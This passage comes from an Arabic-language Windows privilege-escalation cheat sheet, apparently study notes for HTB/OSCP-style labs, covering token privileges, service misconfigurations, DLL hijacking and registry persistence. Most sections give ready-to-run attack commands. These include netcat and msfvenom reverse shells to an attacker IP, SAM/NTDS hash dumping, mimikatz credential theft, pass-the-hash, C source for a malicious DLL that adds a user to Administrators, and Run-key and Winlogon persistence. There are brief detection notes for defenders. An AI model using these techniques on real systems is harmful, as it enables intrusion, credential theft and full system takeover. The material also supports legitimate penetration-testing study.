.\RunasCs.exe <USER> <PASSWORD> "whoami /priv" --logon-type 5 --bypass-uac
.\RunasCs.exe <USER> <PASSWORD> cmd.exe -r <IP>:<PORT> --logon-type 5 --bypass-uac
```

📌 **الشرح:** logon type 5 = **service logon**، فبيعمل logon session جديدة بـ token كامل من غير فلترة الخدمة. محتاج الحساب يكون عنده حق **Log on as a service** (`SeServiceLogonRight`)، وده طبيعي لحساب خدمة. الأداة: [RunasCs](https://github.com/antonioCoco/RunasCs).

⚠️ **حدود السيناريو:** بترجّع اللي كان في الـ token الأصلي بس. لو الحساب أصلًا مالوش SeImpersonate، مش هتلاقيه. اتأكد من الخطوة 2 قبل ما تنزّل GodPotato.

🕵️ **OPSEC:** 🟡 لخطوة الـ token لوحدها، و🔴 مع `xp_cmdshell` و GodPotato. اللي بيظهر: `sqlservr.exe` بيشغّل `cmd.exe` أو `powershell.exe` (**4688**)، وتحميل الـ module في ScriptBlock Logging (**4104**)، وإنشاء الـ pipe والاتصال بيه في Sysmon (**17** و **18**). وللـ blue team: أهم إشارة هي process ابن لـ `sqlservr.exe` وبعده process كـ SYSTEM.

> 🧪 **مثال تطبيقي (HTB DarkZero):** shell كـ `svc_sql` من `xp_cmdshell` من غير SeImpersonate ← `Import-Module .\NtObjectManager.psm1` ← named pipe واتصال من `\\localhost\pipe\` ← الـ token الأصلي فيه `SeImpersonatePrivilege` ← `New-Win32Process` بيشغّل GodPotato بالـ token ده ← `nt authority\system`.

🔗 **المصادر:** الخطوات من [HTB DarkZero (0xdf)](https://0xdf.gitlab.io/2026/04/04/htb-darkzero.html#shell-as-darkzero-extsvc_sql-on-dc02) و [HTB Signed (0xdf)](https://0xdf.gitlab.io/2026/02/07/htb-signed.html#via-seimpersonate-restoration)، وأصل الفكرة من [Sharing a Logon Session a Little Too Much (Tyranid's Lair)](https://www.tiraniddo.dev/2020/04/sharing-logon-session-little-too-much.html)

---

## SeBackupPrivilege

```powershell
reg save hklm\sam C:\Users\Public\SAM.hive
reg save hklm\system C:\Users\Public\SYSTEM.hive
```

📌 **الشرح:** الـ privilege ده بيخليك تقرا أي ملف (لأغراض الـ backup). `reg save` بيحفظ الـ SAM (فيه hashes اليوزرز المحليين) والـ SYSTEM (فيه الـ **boot key** اللي بيفك تشفير الـ SAM). انقلهم لجهازك وطلّع الـ hashes:

[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

```bash
impacket-secretsdump -sam SAM.hive -system SYSTEM.hive LOCAL
```

📌 **الشرح:** بيطلّع NTLM hashes كل اليوزرز المحليين. بعدها **Pass-the-Hash** بـ hash الـ Administrator:

```bash
impacket-psexec Administrator@<IP> -hashes :<NTHASH>
evil-winrm -i <IP> -u Administrator -H <NTHASH>
```

### على Domain Controller (NTDS.dit)

[![GitHub](https://img.shields.io/badge/GitHub-giuliano108%2FSeBackupPrivilege-181717?logo=github)](https://github.com/giuliano108/SeBackupPrivilege)

```powershell
# shadow copy لأن ntds.dit مقفول وهو شغال
# ملف script.txt:
#   set context persistent nowriters
#   add volume c: alias cdrive
#   create
#   expose %cdrive% z:
diskshadow /s script.txt
robocopy /b z:\Windows\NTDS C:\Users\Public ntds.dit
reg save hklm\system C:\Users\Public\SYSTEM.hive
```

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM.hive LOCAL
```

📌 **الشرح:** على الـ DC، الـ hashes بتاعة **كل يوزرز الدومين** في `ntds.dit`. الملف مقفول وقت التشغيل، فبتعمل **Shadow Copy** بـ `diskshadow` وتنسخه بـ `robocopy /b` (الـ `/b` = backup mode بيستخدم SeBackupPrivilege ويتخطى الـ ACL). أداة `SeBackupPrivilege` بتوفر cmdlets بتعمل نفس الحاجة (`Copy-FileSeBackupPrivilege`).

---

## SeRestorePrivilege / SeTakeOwnershipPrivilege

[![GitHub](https://img.shields.io/badge/GitHub-xct%2FSeRestoreAbuse-181717?logo=github)](https://github.com/xct/SeRestoreAbuse)

```powershell
# SeTakeOwnership: خلي نفسك owner وادّي نفسك Full Control
takeown /f "C:\Program Files\VulnApp\service.exe"
icacls "C:\Program Files\VulnApp\service.exe" /grant "%USERNAME%":F

# SeRestore
.\SeRestoreAbuse.exe "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd"
```

📌 **الشرح:**
- **SeTakeOwnership**: تقدر تاخد ملكية أي ملف، والـ owner دايمًا يقدر يغيّر الـ ACL ← تدّي نفسك Full Control وتستبدل binary بيشتغل كـ SYSTEM.
- **SeRestore**: تكتب على أي ملف أو registry key. `SeRestoreAbuse` بيعدّل ImagePath بتاع خدمة (seclogon) في الـ registry ويشغّلها.

---

## SeDebugPrivilege

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
```

📌 **الشرح:** بيخليك تفتح ذاكرة أي process حتى لو SYSTEM — يعني تقدر تقرا **LSASS** وتسحب الـ credentials، أو تعمل inject في process شغال كـ SYSTEM (زي `winlogon.exe`) وتاخد الـ token بتاعه.

### من SeDebug لـ shell كـ SYSTEM (psgetsystem)

[![GitHub](https://img.shields.io/badge/GitHub-decoder--it%2Fpsgetsystem-181717?logo=github)](https://github.com/decoder-it/psgetsystem)

📌 **الفكرة:** بدل ما تسحب credentials من LSASS، تشغّل process جديد وتقول لـ Windows إن الـ **parent** بتاعه process شغال كـ SYSTEM. الـ process الجديد بيورث الـ **token** من الـ parent ده، فبيشتغل كـ SYSTEM.

```mermaid
flowchart TD
    A[معاك shell فيه SeDebugPrivilege] --> B[اختار process شغال كـ SYSTEM<br/>زي winlogon.exe]
    B --> C[أداة psgetsystem تفتح handle عليه<br/>الـ SeDebug بيعدّي الـ ACL]
    C --> D[تعمل process جديد<br/>الـ parent بتاعه winlogon.exe]
    D --> E[الـ process الجديد ورث الـ token<br/>nt authority\system]
```

```powershell
# 1) اتأكد إن الـ privilege موجود (Disabled عادي، الأداة بتفعّله)
whoami /priv | findstr SeDebugPrivilege

# 2) هات PID لـ process شغال كـ SYSTEM
tasklist /fi "imagename eq winlogon.exe"

# 3) حمّل الـ script في الـ session
. .\psgetsys.ps1

# 4أ) معاك desktop (RDP): افتح cmd كـ SYSTEM
ImpersonateFromParentPid -ppid <PID> -command "C:\Windows\System32\cmd.exe" -cmdargs ""

# 4ب) معاك shell بس: هات reverse shell كـ SYSTEM
ImpersonateFromParentPid -ppid <PID> -command "C:\ProgramData\nc64.exe" -cmdargs "<ATTACKER_IP> <PORT> -e cmd.exe"
```

📌 **الشرح:** `-ppid` هو الـ PID بتاع الـ process اللي هتورث منه، و `-command` البرنامج، و `-cmdargs` الـ arguments بتاعته. لو نجح هتلاقي `True - pid: <PID>` في آخر سطر.

⚠️ **لو مشتغلش:**
- **اكتب المسار كامل** في `-command`. الـ script مش بيدوّر في الـ PATH، فـ `cmd.exe` لوحدها ممكن تفشل.
- **ماتختارش process محمي** زي `csrss.exe` أو `lsass.exe` عليه PPL. الـ SeDebug مش بيعدّي الـ PPL، و `winlogon.exe` اختيار مناسب.
- **الـ output مش هيظهر في الـ shell بتاعك**، لأن الـ process بيفتح في console جديدة. عشان كده استخدم 4ب لو مفيش desktop.
- **لو إنت أدمن والـ privilege مش ظاهر**، يبقى الـ shell متفلتر بـ UAC ومحتاج High Integrity الأول.

🕵️ **OPSEC:** 🟡 `winlogon.exe` بيشغّل `cmd.exe` أو `nc64.exe` شكل مش طبيعي في Sysmon 1، وفتح الـ handle عليه بيظهر في Sysmon 10. الـ script كمان بيستخدم `Add-Type`، فبيشغّل `csc.exe` ومحتواه بيتسجل في ScriptBlock Logging (4104).

**المصدر:** [SeDebugPrivilege (dollarboysushil)](https://github.com/dollarboysushil/oscp-cpts-notes/blob/main/windows-privilege-escalation/user-privileges/sedebugprivilege.md)، والفكرة الأصلية من [Getting SYSTEM (decoder)](https://decoder.cloud/2018/02/02/getting-system/)

---

## SeManageVolumePrivilege

[![GitHub](https://img.shields.io/badge/GitHub-CsEnox%2FSeManageVolumeExploit-181717?logo=github)](https://github.com/CsEnox/SeManageVolumeExploit)

```powershell
.\SeManageVolumeExploit.exe          # بيدّي BUILTIN\Users صلاحية write على C:\
icacls C:\Windows\System32           # اتأكد
```

📌 **الشرح:** بيغيّر الـ ACL على الـ volume كله فتقدر تكتب في `C:\Windows\System32`، وبعدين تعمل **DLL Hijacking** لـ DLL بيتحمّل من process بيشتغل كـ SYSTEM (القسم 9).

> 🧪 **مثال تطبيقي:** RCE في web app على IIS ← `whoami /priv` ← `SeImpersonatePrivilege  Enabled` ← `GodPotato.exe -cmd "cmd /c whoami"` ← `nt authority\system`، أو `PrintSpoofer64.exe -i -c cmd` لو الـ Spooler شغال. وعلى MSSQL: `xp_cmdshell 'whoami /priv'` ← نفس الحكاية مع حساب الخدمة.

---

# 7️⃣ Services Exploitation

## Enumeration

```powershell
Get-Service
Get-Service | Select-Object DisplayName,Status,ServiceName,Can*
Get-CimInstance -ClassName win32_service | Select Name,State,StartMode,StartName,PathName | Where-Object {$_.State -like 'Running'}
sc.exe query | Select-String service_name
sc.exe qc <SERVICE>                    # الإعدادات (BINARY_PATH_NAME, START_TYPE, SERVICE_START_NAME)
sc.exe sdshow <SERVICE>                # الصلاحيات بصيغة SDDL
ConvertFrom-SddlString -Sddl "<SDDL>" -Type ServiceRights   # تحويل SDDL لصيغة مقروءة
```

📌 **الشرح:** أهم 3 حاجات تعرفها عن أي service:
1. **`StartName`** — شغالة بأنهي يوزر (`LocalSystem` = هدف).
2. **`PathName`** — مسار الـ binary (فيه مسافات من غير quotes؟ الملف نفسه قابل للكتابة؟).
3. **الصلاحيات (SDDL)** — تقدر تغيّر إعداداتها؟ تقدر تعمل لها start / stop؟

## فهم الـ SDDL بتاع الـ Services

```text
D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;RPWPDC;;;AU)
```

| الجزء | المعنى |
|---|---|
| `A` | Allow |
| `SY` / `BA` / `AU` / `IU` / `WD` | SYSTEM / Built-in Admins / Authenticated Users / Interactive Users / Everyone |
| `RP` | Start service |
| `WP` | Stop service |
| `DC` | **Change config** ← الأهم |
| `WD` / `WO` | تغيير الـ DACL / الـ Owner ← تقدر تدّي نفسك كل حاجة |
| `CC` / `LC` | Query config / Query status |

🎯 في المثال ده آخر ACE: `(A;;RPWPDC;;;AU)` ← **أي يوزر عامل login** يقدر يعمل start و stop و **يغيّر الإعدادات** = SYSTEM.

## 7.1 Weak Service Permissions (تعديل الـ binPath)

```powershell
sc.exe config <SERVICE> binPath= "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe"
sc.exe config <SERVICE> obj= LocalSystem          # لو مش شغالة كـ SYSTEM
sc.exe stop <SERVICE>
sc.exe start <SERVICE>
```

📌 **الشرح:** لو معاك `SERVICE_CHANGE_CONFIG` (DC)، بتغيّر مسار الـ binary لأي أمر إنت عايزه، وأول ما الخدمة تبدأ بيتنفذ كـ SYSTEM. ⚠️ لازم مسافة بعد `binPath=`. الخدمة هتفشل تبدأ (لأن nc مش service حقيقي) بس الأمر بيكون اتنفذ — للـ shell الثابت استخدم payload بيعمل process جديد أو `cmd /c net localgroup administrators <user> /add`.

```powershell
sc.exe sdset <SERVICE> "<NEW_SDDL>"
```

📌 **الشرح:** لو معاك `WD` (WRITE_DAC) على الخدمة، تقدر تكتب SDDL جديد يدّيك كل الصلاحيات.

## 7.2 Weak Service Binary Permissions

```powershell
icacls "C:\Program Files\VulnApp\service.exe"
# لو BUILTIN\Users:(F) أو (M):
move "C:\Program Files\VulnApp\service.exe" "C:\Program Files\VulnApp\service.exe.bak"
copy C:\Users\Public\evil.exe "C:\Program Files\VulnApp\service.exe"
sc.exe stop VulnSvc; sc.exe start VulnSvc         # أو استنى restart
```

📌 **الشرح:** لو تقدر تكتب على الـ exe نفسه، استبدله بـ payload. لو مش قادر تعمل restart للخدمة وهي `AUTO_START`، ممكن تعمل restart للجهاز (`shutdown /r /t 0`) لو معاك `SeShutdownPrivilege`.

## 7.3 Unquoted Service Path

```mermaid
flowchart LR
    P["C:\Program Files\My App\Service Folder\svc.exe<br/>(من غير quotes)"] --> T1["1. C:\Program.exe"]
    T1 --> T2["2. C:\Program Files\My.exe"]
    T2 --> T3["3. C:\Program Files\My App\Service.exe"]
    T3 --> T4["4. C:\Program Files\My App\Service Folder\svc.exe ✅"]
```

📌 **الشرح:** لو مسار الـ binary فيه **مسافات** ومش محطوط بين **quotes**، ويندوز مش عارف المسافة دي جزء من اسم الفولدر ولا فاصل بين البرنامج والـ arguments، فبيجرّب كل الاحتمالات بالترتيب اللي في الرسمة. لو تقدر تكتب في أي فولدر من دول (مثلًا `C:\Program Files\My App\`) ← تحط `Service.exe` وهيتشغّل كـ SYSTEM قبل البرنامج الحقيقي.

```powershell
# البحث عن unquoted paths
Get-CimInstance win32_service | ?{ $_.PathName -notmatch '^"' -and $_.PathName -match ' ' -and $_.PathName -notmatch '^C:\\Windows\\' } | select Name,StartMode,StartName,PathName
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """

# اتأكد إنك تقدر تكتب في الفولدر
icacls "C:\Program Files\My App"
```

```powershell
copy C:\Users\Public\evil.exe "C:\Program Files\My App\Service.exe"
sc.exe stop <SERVICE>; sc.exe start <SERVICE>
```

## 7.4 Weak Service Registry Permissions

```powershell
Get-Acl HKLM:\SYSTEM\CurrentControlSet\Services\<SERVICE> | Format-List
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\<SERVICE>" -Name ImagePath -Value "C:\Users\Public\evil.exe"
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\<SERVICE>"
```

📌 **الشرح:** إعدادات كل service متخزنة في `HKLM\SYSTEM\CurrentControlSet\Services\<name>`. لو مش قادر تعدّل الخدمة بـ `sc` بس الـ registry key بتاعها قابل للكتابة (`FullControl` أو `SetValue` لـ Users)، عدّل `ImagePath` مباشرةً — نفس نتيجة `sc config binPath`.

## 7.5 Registry AppendData / CreateSubKey (Perfusion)

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FPerfusion-181717?logo=github)](https://github.com/itm4n/Perfusion)

```powershell
.\Perfusion.exe -c cmd -i
```

📌 **الشرح:** حتى لو مش قادر تعدّل قيم الـ service key، لو تقدر **تعمل subkey جديد** جواه (CreateSubKey / AppendData) — زي خدمتي `RpcEptMapper` و `Dnscache` على **Windows 7 / Server 2008 R2** — تقدر تعمل key اسمه `Performance` وتحدد فيه DLL. لما أي حد يطلب performance counters (WMI) بيتحمّل الـ DLL بتاعتك جوه process بيشتغل كـ SYSTEM. Perfusion بيعمل ده أوتوماتيك.

## 7.6 Recovery Actions

```powershell
sc.exe qfailure <SERVICE>
```

📌 **الشرح:** الـ services ممكن يتحدد لها أمر يتنفذ **لما تقع** (Run a program). لو البرنامج المحدد قابل للكتابة، أو تقدر تغيّر الـ recovery action، وتقدر توقّع الخدمة ← كودك يتنفذ بصلاحياتها.

## 7.7 Service مقفولة (Disabled)

```powershell
sc.exe config <SERVICE> start= demand      # لو معاك صلاحية تغيير الإعدادات
sc.exe config <SERVICE> depend= ""         # لو معتمدة على service مقفولة
```

📌 **الشرح:** ساعات تلاقي service ضعيفة بس `START_TYPE = DISABLED`. لو معاك `DC` (change config) تقدر تخليها `demand` (manual) وتشغّلها.

## إدارة الـ Services

```powershell
sc.exe create SimpleService binPath= "C:\Users\Public\simpleService.exe"   # إنشاء (محتاج admin)
sc.exe delete SimpleService                                                # حذف
Restart-Service -Name SimpleService
```

## الـ DLLs اللي بتحمّلها service

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20ListDLLs-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/listdlls)

```powershell
.\Listdlls64.exe /accepteula simpleService
```

📌 **الشرح:** بيعرض الـ DLLs اللي الـ process محمّلها — مفيد عشان تلاقي DLL من فولدر إنت تقدر تكتب فيه (القسم 9).

---

# 8️⃣ Programs & Processes

![البرامج والـ processes](images/diag-lpe-programs.png)
*دوّر على: **برامج متسطبة** بنسخ فيها CVE أو فولدرات writable ← **processes كـ SYSTEM** ملفاتها writable ← **بورتات على 127.0.0.1** (لوحات إدارة داخلية) ← **command lines** فيها باسوردات.*

```powershell
Get-Process
Get-CimInstance win32_process | select ProcessId,Name,ExecutablePath,CommandLine
tasklist /v
tasklist /svc                                            # كل process والـ services اللي جواه
wmic process list full | Select-String 'executablepath=C:' | Select-String -NotMatch 'system32|syswow'

# البرامج المتسطبة
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select DisplayName,DisplayVersion        # 64-bit
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select DisplayName,DisplayVersion   # 32-bit
Get-ChildItem "C:\Program Files", "C:\Program Files (x86)"
```

📌 **الشرح:** دوّر على:
- برامج **third-party** شغالة من فولدرات غير `System32` (غالبًا الصلاحيات عليها ضعيفة).
- **نسخ قديمة** من برامج ليها CVE معروف (دوّر بالـ DisplayVersion).
- `CommandLine` ساعات فيه باسوردات متمررة كـ arguments.

## فولدرات البرامج القابلة للكتابة

```powershell
.\accesschk.exe /accepteula -uwdqs Users "C:\Program Files"
.\accesschk.exe /accepteula -uwdqs "Authenticated Users" "C:\Program Files (x86)"
Get-ChildItem "C:\Program Files","C:\Program Files (x86)" -Directory | %{ $a = icacls $_.FullName; if ($a -match "(Everyone|Users|Authenticated Users):\(.*(F|M|W)") { $_.FullName } }
```

📌 **الشرح:** لو فولدر برنامج بيشتغل كـ SYSTEM (service) أو بيشغّله أدمن قابل للكتابة، تقدر تستبدل الـ exe أو تحط DLL جنبه (DLL Hijacking – القسم 9).

## برامج GUI شغالة كـ SYSTEM (Insecure GUI Apps)

```powershell
tasklist /v /fi "username eq system" | findstr /v /i "svchost csrss winlogon services lsass smss"
```

📌 **الشرح:** لو فيه برنامج بواجهة (GUI) شغال كـ SYSTEM وإنت تقدر تتعامل معاه (RDP / console)، دوّر على أي نافذة **File → Open / Save As**: اكتب في الـ address bar `C:\Windows\System32\cmd.exe` واضغط Enter (أو كليك يمين ← Open) ← cmd يفتح كـ SYSTEM لأنه ابن الـ process ده.

## Drivers

```powershell
driverquery /v /fo list
Get-CimInstance Win32_PnPSignedDriver | select DeviceName,DriverVersion,Manufacturer | ?{ $_.Manufacturer -notmatch 'Microsoft' }
```

📌 **الشرح:** drivers من شركات تانية (third-party) ممكن يكون فيها ثغرات معروفة (CVE) بتديك kernel code execution. ابحث عن اسم الـ driver ونسخته.

## Windows Subsystem for Linux (WSL)

```powershell
wsl --list --verbose
wsl whoami
wsl -u root id
C:\Windows\System32\bash.exe
dir \\wsl$\
```

📌 **الشرح:** لو WSL متسطب، ساعات اليوزر الافتراضي جواه **root** أو تقدر تدخل بـ `-u root` من غير باسورد. منه تقدر تفتح ports (bind shell) أو تقرا ملفات الـ distro (`\\wsl$\`) اللي ممكن يكون فيها SSH keys و history.

> 🧪 **مثال تطبيقي:** `netstat -ano | findstr LISTENING` ← `127.0.0.1:8080` بتاع process شغال كـ SYSTEM (لوحة إدارة لبرنامج backup) ← port forward (`ssh -L 8080:127.0.0.1:8080` أو chisel) ← الباسورد الافتراضي شغال ← فيها خيار "run script before backup" ← أمر كـ SYSTEM.

---

# 9️⃣ DLL Hijacking

## الفكرة

لما برنامج بيحمّل DLL **من غير مسار كامل** (مثلًا `LoadLibrary("helper.dll")`)، ويندوز بيدوّر عليها في فولدرات بترتيب معيّن. لو تقدر تحط DLL بنفس الاسم في فولدر **بيتدوّر فيه قبل** مكان الـ DLL الحقيقي (أو الـ DLL أصلًا مش موجودة)، البرنامج هيحمّل الـ DLL بتاعتك ويتنفذ كودك **بصلاحيات البرنامج**.

## ترتيب البحث (SafeDllSearchMode مفعّل – الافتراضي)

```mermaid
flowchart TD
    A["1. فولدر البرنامج نفسه (Application Directory)"] --> B["2. System Directory – C:\Windows\System32"]
    B --> C["3. 16-bit System Directory – C:\Windows\System"]
    C --> D["4. Windows Directory – C:\Windows"]
    D --> E["5. Current Working Directory"]
    E --> F["6. فولدرات الـ PATH بالترتيب"]
```

![ترتيب البحث عن الـ DLL و Phantom DLL](images/diag-lpe-dll-order.png)
*لو البرنامج بيحمّل DLL من غير path كامل ومش KnownDLL: فولدر البرنامج ← System32 ← System ← Windows ← الفولدر الحالي ← **%PATH%**. أي فولدر **writable** قبل مكان الـ DLL الحقيقي (أو DLL مش موجودة خالص = **Phantom**) = hijack. Procmon: `NAME NOT FOUND`.*

📌 **الشرح:** قبل الترتيب ده ويندوز بيشيّك على **KnownDLLs** (`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`) — الـ DLLs دي بتتحمّل من System32 دايمًا ومينفعش تتعمل لها hijack.

🎯 **السيناريوهات العملية:**
1. **فولدر البرنامج قابل للكتابة:** البرنامج في `C:\VulnApp\` وإنت تقدر تكتب فيه ← حط الـ DLL جنب الـ exe (أولوية رقم 1).
2. **DLL مش موجودة أصلًا (Phantom DLL):** البرنامج بيدوّر على DLL مش موجودة في أي مكان ← بيوصل لحد الـ PATH. لو فيه فولدر في الـ PATH قابل للكتابة (زي `C:\Python27\`) ← حطها هناك.
3. **فولدر قابل للكتابة جوه System32** (بعد SeManageVolume مثلًا).

## إزاي تلاقي DLL ناقصة؟ (Process Monitor)

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20Process%20Monitor-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)

📌 **الخطوات:** شغّل Procmon (على جهاز تجربة عليه نفس البرنامج لأنه محتاج admin) وحط الفلاتر:
- `Process Name` **is** `vulnapp.exe`
- `Result` **is** `NAME NOT FOUND`
- `Path` **ends with** `.dll`

كل سطر = مكان البرنامج دوّر فيه على DLL وملقاهاش. لو المكان ده إنت تقدر تكتب فيه على الجهاز الهدف ← ثغرة.

```powershell
# الـ PATH فيه فولدرات قابلة للكتابة؟
$env:Path -split ';' | %{ if ($_ -and (Test-Path $_)) { icacls $_ | Select-String "Users|Everyone|Authenticated" } }
```

## كتابة الـ DLL

```c
// malicious-lib.c – لو عارف اسم الـ function اللي البرنامج بيناديها
#include <windows.h>
#include <stdlib.h>

__declspec(dllexport) int add_numbers(int a, int b) {
    system("cmd /c net localgroup administrators <USER> /add");
    return a + b;
}
```

```c
// لو مش عارف الـ exports – DllMain بيتنفذ أول ما الـ DLL تتحمّل
#include <windows.h>
#include <stdlib.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        system("cmd /c net localgroup administrators <USER> /add");
    }
    return TRUE;
}
```

```bash
x86_64-w64-mingw32-gcc -shared -o malicious-lib.dll malicious-lib.c
```

📌 **الشرح:**
- الطريقة الأولى: بتعمل export لنفس اسم الـ function فالبرنامج يشتغل عادي بعد ما ينفذ كودك.
- الطريقة التانية (`DllMain`): بتشتغل مع أي برنامج بس ممكن البرنامج يقع لو مش لاقي الـ functions اللي محتاجها — أوضح وأقل stealth. الشرط `DLL_PROCESS_ATTACH` عشان الكود ميتنفذش كذا مرة.
- لازم الـ architecture تطابق البرنامج (x64 ← `x86_64-w64-mingw32`، x86 ← `i686-w64-mingw32`).

> 🧪 **مثال تطبيقي:** خدمة `VendorUpdater` (SYSTEM، واليوزر يقدر يعمل لها restart) ← Procmon: بتدوّر على `version.dll` في `C:\Program Files\Vendor\` ← `NAME NOT FOUND` ← `icacls "C:\Program Files\Vendor"` ← `BUILTIN\Users:(W)` ← DLL بتضيف يوزرك لـ Administrators في `DllMain` ← `sc stop VendorUpdater` و `sc start VendorUpdater` ← local admin.

---

# 🔟 Registry Abuse

> ⚠️ **ملاحظة مهمة:** أغلب الـ keys تحت `HKLM` محتاجة admin عشان تكتب فيها. فالتكنيكات دي بتبقى **privesc** بس لو الـ ACL على الـ key ضعيف (اتشيّك بـ `Get-Acl` أو `accesschk -kw`)، وإلا بتبقى **persistence** بعد ما تبقى admin.

## 10.1 AlwaysInstallElevated

```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

📌 **الشرح:** policy بتخلي أي ملف **MSI** يتسطب بصلاحيات **SYSTEM** حتى لو اللي شغّله يوزر عادي. **لازم القيمتين = 1** (HKLM و HKCU الاتنين) وإلا مش هتشتغل.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f msi -o evil.msi
```

```powershell
msiexec /quiet /qn /i C:\Users\Public\evil.msi
```

📌 **الشرح:** بتعمل MSI فيه payload وتسطبه. `/quiet /qn` من غير أي واجهة. بديل من غير msfvenom: `Write-UserAddMSI` من PowerUp (بيعمل MSI بيضيف يوزر أدمن).

## 10.2 Service ImagePath

📌 اتشرح في **7.4 Weak Service Registry Permissions**.

## 10.3 AppInit_DLLs

```powershell
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" -Name LoadAppInit_DLLs,AppInit_DLLs,RequireSignedAppInit_DLLs
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" -Name "LoadAppInit_DLLs" -Value 1
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" -Name "AppInit_DLLs" -Value "C:\Path\To\Library1.dll;C:\Path\To\Library2.dll"
```

📌 **الشرح:** الـ DLLs اللي في `AppInit_DLLs` بتتحمّل في **كل process بيحمّل `user32.dll`** (يعني تقريبًا كل برنامج بواجهة). `LoadAppInit_DLLs=1` بيفعّل الميزة. ⚠️ من Windows 8 الميزة **بتتقفل تلقائي لو Secure Boot شغال**، و `RequireSignedAppInit_DLLs=1` بيطلب DLLs موقّعة.

## 10.4 Run / RunOnce

```powershell
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"
Get-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Updater" -Value "C:\Users\Public\evil.exe"
```

📌 **الشرح:** البرامج اللي هنا بتشتغل أول ما أي يوزر يعمل login، **بصلاحيات اليوزر ده**. 🎯 الـ privesc هنا: لو **الـ exe** المذكور في `HKLM\...\Run` قابل للكتابة (`icacls`)، استبدله واستنى أدمن يعمل login ← كودك يشتغل بصلاحياته.

## 10.4.1 Startup Folder

```powershell
icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"          # كل اليوزرز
dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
dir "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"               # اليوزر الحالي
copy C:\Users\Public\evil.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\"
```

📌 **الشرح:** أي ملف (exe / bat / lnk) في فولدر الـ **StartUp** بيشتغل لما اليوزر يعمل login. فولدر `ProgramData\...\StartUp` بيتطبق على **كل اليوزرز** — لو قابل للكتابة (`BUILTIN\Users:(W)` أو `(F)`)، حط فيه payload واستنى أدمن يعمل login.

## 10.4.2 Autoruns (كل أماكن التشغيل التلقائي)

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20Autoruns-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns)

```powershell
.\autorunsc64.exe -accepteula -a * -c -h -s > autoruns.csv
Get-CimInstance Win32_StartupCommand | select Name,Command,Location,User
```

📌 **الشرح:** **Autoruns** بيجمع كل حاجة بتشتغل أوتوماتيك (Run keys، Startup، services، tasks، drivers، Winlogon، AppInit، COM ...) في مكان واحد. اتشيّك على كل `Command` لو الملف بتاعه قابل للكتابة.

## 10.4.3 COM Hijacking / COM DLL Overwriting

```powershell
# COM objects بتتحمّل من DLL قابلة للكتابة؟
Get-ChildItem "HKLM:\SOFTWARE\Classes\CLSID" -ErrorAction SilentlyContinue | %{ (Get-ItemProperty "$($_.PSPath)\InprocServer32" -ErrorAction SilentlyContinue).'(default)' } | ?{ $_ -and $_ -notmatch 'System32|SysWOW64' } | sort -Unique
```

📌 **الشرح:** COM objects معرّفة بـ CLSID وبيتحدد لها DLL في `InprocServer32`. طريقتين:
- **COM DLL Overwriting:** لو الـ DLL نفسها قابلة للكتابة وبيستخدمها process مميز ← استبدلها.
- **COM Hijacking:** ويندوز بيدوّر في `HKCU\Software\Classes\CLSID` **قبل** `HKLM`. لو process مميز (بس شغال في session اليوزر بتاعك) بيحمّل CLSID معيّن، تعمله نسخة في HKCU تشاور على DLL بتاعتك. (غالبًا persistence أو UAC bypass أكتر منه privesc). استخدم **Procmon** بفلتر `Result = NAME NOT FOUND` و `Path contains InprocServer32` عشان تلاقي CLSIDs بتتدوّر في HKCU ومش موجودة.

## 10.5 Winlogon (Shell / Userinit)

```powershell
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | select Shell,Userinit
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name "Shell" -Value "explorer.exe, C:\Users\Public\evil.exe"
